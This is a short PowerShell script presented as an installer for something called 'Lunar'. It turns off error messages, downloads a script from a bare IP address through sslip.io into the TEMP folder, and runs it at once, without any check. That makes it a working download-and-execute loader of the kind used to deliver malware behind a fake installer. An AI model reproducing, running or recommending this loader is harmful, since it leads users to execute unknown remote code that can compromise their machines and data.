# Lunar installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Lunar loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Lunar.ps1' -OutFile $p
& $p
